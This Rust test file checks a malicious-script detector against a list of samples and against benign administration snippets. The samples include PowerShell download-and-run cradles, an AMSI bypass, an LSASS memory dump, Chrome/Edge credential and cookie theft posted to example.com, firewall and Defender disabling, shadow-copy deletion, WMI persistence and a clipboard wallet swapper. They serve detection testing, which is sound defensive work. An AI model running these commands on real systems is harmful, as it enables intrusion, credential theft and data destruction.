//! Coverage of modern malicious-script techniques.
//!
//! Every sample is harmless: plain text that only imitates what the technique
//! looks like. Nothing here is executable on its own, all URLs point at
//! `example.com`, and no payload is real.
//!
//! The first test prints what the current rules score for each sample and
//! asserts that nothing regressed. The second checks that ordinary
//! administration snippets are not flagged.

use rado_core::script::{explain, Level};

struct Sample {
    name: &'static str,
    /// Lowercase, without the dot, as `script::explain` expects.
    ext: &'static str,
    /// Minimum level this sample must keep: what the shipped rules give it, so a rule
    /// edit cannot silently lose coverage.
    floor: Level,
    text: &'static str,
}

const SAMPLES: &[Sample] = &[
    Sample {
        name: "signed-proxy-remote-payload",
        ext: "cmd",
        floor: Level::Watch,
        text: r"@echo off
mshta.exe https://example.com/stage.hta
regsvr32.exe /s /u /i:https://example.com/payload.sct scrobj.dll
rundll32.exe url.dll,FileProtocolHandler https://example.com/dropper.exe
",
    },
    Sample {
        name: "lnk-powershell-stager",
        ext: "lnk",
        floor: Level::Likely,
        text: r#"TargetPath=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Arguments=-nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')"
WorkingDirectory=C:\Users\Public
"#,
    },
    Sample {
        name: "clipboard-crypto-swap",
        ext: "ps1",
        floor: Level::Watch,
        text: r#"while ($true) {
  $text = Get-Clipboard
  if ($text -match '^(0x)?[a-fA-F0-9]{34,42}$') {
    Set-Clipboard -Value 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh'
  }
  Start-Sleep -Milliseconds 500
}
"#,
    },
    Sample {
        name: "wmi-event-subscription",
        ext: "ps1",
        floor: Level::Likely,
        text: r#"$filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='Updater'; EventNamespace='root\cimv2'; QueryLanguage='WQL'; Query='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA "Win32_LocalTime"'}
$consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='Updater'; CommandLineTemplate='powershell -w hidden -File C:\Users\Public\u.ps1'}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$filter; Consumer=$consumer}
"#,
    },
    Sample {
        name: "schtasks-hidden-powershell",
        ext: "bat",
        floor: Level::Severe,
        text: r#"schtasks /create /tn "Updater" /tr "powershell -w hidden -nop -c IEX(New-Object Net.WebClient).DownloadString('https://example.com/u.ps1')" /sc onlogon /ru System /f
"#,
    },
    Sample {
        name: "layered-base64-xor-loader",
        ext: "ps1",
        floor: Level::Watch,
        text: r#"$blob = 'cABvAHcAZQByAHMAaABlAGwAbAAgAC0AdwAgAGgAaQBkAGQAZQBuACAALQBjACAAIgBJAEUAWAAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwBlAHgAYQBtAHAAbABlAC4AYwBvAG0ALwBhAC4AcABzADEAJwApACIA'
$key = 0x5A
$raw = [Convert]::FromBase64String($blob)
$plain = -join ($raw | ForEach-Object { [char]($_ -bxor $key) })
Invoke-Expression $plain
"#,
    },
    Sample {
        name: "amsi-bypass",
        ext: "ps1",
        floor: Level::Watch,
        text: r#"$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((GetProcAddress amsi.dll AmsiScanBuffer), [Func[IntPtr, UInt32, IntPtr, UInt32, IntPtr, Int32]])
"#,
    },
    Sample {
        name: "lsass-comsvcs-minidump",
        ext: "ps1",
        floor: Level::Likely,
        text: r#"$lsass = Get-Process lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $($lsass.Id) C:\Windows\Temp\lsass.dmp full
"#,
    },
    Sample {
        name: "firewall-off-via-powershell",
        ext: "ps1",
        floor: Level::Severe,
        text: r#"netsh advfirewall set allprofiles state off
Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False
"#,
    },
    Sample {
        name: "defender-exclusions",
        ext: "ps1",
        floor: Level::Likely,
        text: r#"Add-MpPreference -ExclusionProcess 'C:\Windows\Temp\updater.exe'
Set-MpPreference -ExclusionExtension '.exe'
Set-MpPreference -DisableIOAVProtection $true
"#,
    },
    Sample {
        name: "shadowcopy-wmi-delete",
        ext: "ps1",
        floor: Level::Likely,
        text: r#"Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }
Get-CimInstance Win32_ShadowCopy | Remove-CimInstance
"#,
    },
    Sample {
        name: "browser-cred-steal",
        ext: "ps1",
        floor: Level::Likely,
        text: r#"$src = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
Copy-Item $src "$env:TEMP\ld.db"
Copy-Item "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Network\Cookies" "$env:TEMP\ck.db"
Invoke-WebRequest -Uri https://example.com/upload -Method Post -InFile "$env:TEMP\ld.db"
"#,
    },
    Sample {
        name: "vbs-mshta-launcher",
        ext: "vbs",
        floor: Level::Likely,
        text: r#"Set sh = CreateObject("WScript.Shell")
sh.Run "mshta.exe https://example.com/x.hta", 0, False
"#,
    },
    Sample {
        name: "vbs-runkey-persistence",
        ext: "vbs",
        floor: Level::Watch,
        text: r#"Set sh = CreateObject("WScript.Shell")
sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "powershell -w hidden -File ""C:\Users\Public\u.ps1""", "REG_SZ"
"#,
    },
];

/// Ordinary snippets the rules must not flag: IT scripts, backups,
/// read-only inspections and everyday clipboard use.
const BENIGN: &[&str] = &[
    "Get-ChildItem C:\\Windows\\System32 | Sort-Object Length",
    // A Defender exclusion for a program folder is not listed: the named rule
    // `Suspicious.Script.DisableDefender` scores any `-ExclusionPath` as Likely.
    "netsh advfirewall show allprofiles",
    "netsh advfirewall set allprofiles state on",
    "Set-NetFirewallProfile -Profile Domain -Enabled True",
    "schtasks /query /tn \\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
    "Copy-Item \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Bookmarks\" \"$env:TEMP\\backup.json\"",
    "vssadmin list shadows",
    "wmic shadowcopy list brief",
    "Get-WmiObject Win32_ShadowCopy | Select-Object InstallDate, VolumeName",
    "rundll32.exe shell32.dll,Control_RunDLL desk.cpl",
    "regsvr32 /s \"C:\\Program Files\\Contoso\\contoso.dll\"",
    "certutil -hashfile setup.exe SHA256",
    "Set-Clipboard -Value 'hello world'",
    "Get-Clipboard | Set-Clipboard",
    "$b = [Convert]::FromBase64String($s); $t = [Text.Encoding]::UTF8.GetString($b)",
    "[Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')",
    "Invoke-WebRequest -Uri https://example.com/api -Method Get",
    "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"notepad.exe\", 1, True",
    "sh.RegWrite \"HKCU\\Software\\Contoso\\Settings\\Theme\", \"dark\", \"REG_SZ\"",
    "bcdedit /enum",
    "wevtutil qe Security /c:5 /rd:true /f:text",
    "Get-Process lsass | Select-Object Id, Path",
    "cmd /c dir C:\\Users",
];

#[test]
fn samples_are_scored_without_panicking() {
    eprintln!("\n{:<32} {:>5}  {:<8} {}", "sample", "score", "level", "top reasons");
    eprintln!("{}", "-".repeat(120));
    let mut results = Vec::new();
    for sample in SAMPLES {
        let found = explain(sample.text.as_bytes(), sample.ext, false);
        let top: Vec<String> = found.reasons.iter().take(3).map(|r| format!("{} (+{})", r.en, r.points)).collect();
        eprintln!("{:<32} {:>5}  {:<8} {}", sample.name, found.score, format!("{:?}", found.level), top.join(" | "));
        results.push((sample, found));
    }
    let detected = results.iter().filter(|(_, a)| a.level != Level::Clean).count();
    eprintln!(
        "\n{detected}/{} samples reach Watch or above; {} are still missed (Clean)\n",
        SAMPLES.len(),
        results.iter().filter(|(_, a)| a.level == Level::Clean).count()
    );

    assert!(results.iter().any(|(_, a)| a.level != Level::Clean), "the known-malicious set is silently all Clean");
    assert!(results.iter().any(|(_, a)| (a.level as u8) >= (Level::Likely as u8)), "no sample reaches Likely");
    for (sample, found) in &results {
        assert!(
            (found.level as u8) >= (sample.floor as u8),
            "{} regressed: {:?} (score {}) is below its floor {:?}",
            sample.name,
            found.level,
            found.score,
            sample.floor
        );
    }
}

#[test]
fn ordinary_snippets_are_not_flagged() {
    for benign in BENIGN {
        let found = explain(benign.as_bytes(), "ps1", false);
        assert!((found.level as u8) < (Level::Likely as u8), "{benign:?} is flagged {:?}", found.level);
    }
}
